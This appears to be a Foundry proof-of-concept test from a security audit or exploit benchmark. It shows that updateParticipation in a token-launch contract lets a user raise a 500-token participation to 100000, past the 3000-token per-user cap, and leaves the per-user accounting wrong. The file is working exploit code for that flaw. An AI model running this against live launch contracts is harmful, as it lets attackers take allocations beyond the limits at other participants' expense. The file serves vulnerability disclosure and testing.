// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_259_L00_r3 is ExhibitHarness {
    bytes32 constant GROUP_ID = keccak256("exploit-group");
    bytes32 constant PREV_ID = keccak256("prev-part");
    bytes32 constant NEW_ID = keccak256("new-part");
    bytes32 constant USER_ID = keccak256("attacker-user");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        address attacker = user1;
        _attacker(attacker);

        _createGroup();

        ParticipationRequest memory req = _makeParticipateRequest(attacker);
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();

        UpdateParticipationRequest memory ureq = _makeUpdateRequest(attacker);
        bytes memory usig = _signRequest(abi.encode(ureq));
        vm.prank(attacker);
        launch.updateParticipation(ureq, usig);

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_ID);
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(GROUP_ID);
        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "max bypass failed");
        assertLt(
            launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID),
            info.tokenAmount,
            "accounting mismatch not observed"
        );
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 1000000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _makeParticipateRequest(address attacker) private view returns (ParticipationRequest memory) {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PREV_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _makeUpdateRequest(address attacker) private view returns (UpdateParticipationRequest memory) {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PREV_ID,
            newLaunchParticipationId: NEW_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 100000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
